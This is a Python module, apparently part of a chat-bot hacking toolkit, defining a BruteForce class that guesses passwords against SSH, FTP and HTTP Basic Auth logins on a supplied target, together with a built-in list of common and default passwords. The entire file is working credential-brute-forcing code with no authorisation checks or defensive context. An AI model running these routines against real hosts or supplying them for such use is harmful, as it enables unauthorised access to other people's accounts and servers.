import asyncio
import paramiko
import ftplib
import aiohttp
from config import Config

class BruteForce:
    def __init__(self):
        self.timeout = Config.TIMEOUT
    
    async def ssh_brute(self, target, username, wordlist):
        try:
            result = f"🔓 **SSH Brute Force**\n\n"
            result += f"Target: `{target}:22`\n"
            result += f"Username: `{username}`\n"
            result += f"Wordlist: {len(wordlist)} passwords\n\n"
            
            found = None
            tested = 0
            
            for password in wordlist[:100]:
                tested += 1
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    
                    ssh.connect(
                        target,
                        port=22,
                        username=username,
                        password=password.strip(),
                        timeout=self.timeout,
                        allow_agent=False,
                        look_for_keys=False
                    )
                    
                    found = password.strip()
                    ssh.close()
                    break
                
                except paramiko.AuthenticationException:
                    continue
                except:
                    break
            
            if found:
                result += f"✅ **SUCCESS!**\n\n"
                result += f"Password Found: `{found}`\n"
                result += f"Attempts: {tested}\n"
            else:
                result += f"❌ Password not found\n"
                result += f"Tested: {tested} passwords\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def ftp_brute(self, target, username, wordlist):
        try:
            result = f"🔓 **FTP Brute Force**\n\n"
            result += f"Target: `{target}:21`\n"
            result += f"Username: `{username}`\n"
            result += f"Wordlist: {len(wordlist)} passwords\n\n"
            
            found = None
            tested = 0
            
            for password in wordlist[:100]:
                tested += 1
                try:
                    ftp = ftplib.FTP()
                    ftp.connect(target, 21, timeout=self.timeout)
                    ftp.login(username, password.strip())
                    
                    found = password.strip()
                    ftp.quit()
                    break
                
                except ftplib.error_perm:
                    continue
                except:
                    break
            
            if found:
                result += f"✅ **SUCCESS!**\n\n"
                result += f"Password Found: `{found}`\n"
                result += f"Attempts: {tested}\n"
            else:
                result += f"❌ Password not found\n"
                result += f"Tested: {tested} passwords\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def http_brute(self, url, username, wordlist):
        try:
            result = f"🔓 **HTTP Brute Force**\n\n"
            result += f"Target: `{url}`\n"
            result += f"Username: `{username}`\n"
            result += f"Wordlist: {len(wordlist)} passwords\n\n"
            
            found = None
            tested = 0
            
            async with aiohttp.ClientSession() as session:
                for password in wordlist[:50]:
                    tested += 1
                    try:
                        auth = aiohttp.BasicAuth(username, password.strip())
                        
                        async with session.get(url, auth=auth, timeout=aiohttp.ClientTimeout(total=self.timeout)) as response:
                            if response.status == 200:
                                found = password.strip()
                                break
                    
                    except:
                        continue
            
            if found:
                result += f"✅ **SUCCESS!**\n\n"
                result += f"Password Found: `{found}`\n"
                result += f"Attempts: {tested}\n"
            else:
                result += f"❌ Password not found\n"
                result += f"Tested: {tested} passwords\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    def generate_wordlist(self, pattern):
        common_passwords = [
            'admin', 'password', '123456', '12345678', 'qwerty',
            'abc123', 'monkey', '1234567', 'letmein', 'trustno1',
            'dragon', 'baseball', 'iloveyou', 'master', 'sunshine',
            'ashley', 'bailey', 'passw0rd', 'shadow', '123123',
            'admin123', 'root', 'toor', 'pass', 'test',
            'guest', 'admin@123', 'administrator', 'welcome',
            'password1', 'password123', 'qwerty123'
        ]
        
        if pattern == 'common':
            return common_passwords
        elif pattern == 'numbers':
            return [str(i).zfill(6) for i in range(0, 100)]
        else:
            return common_passwords
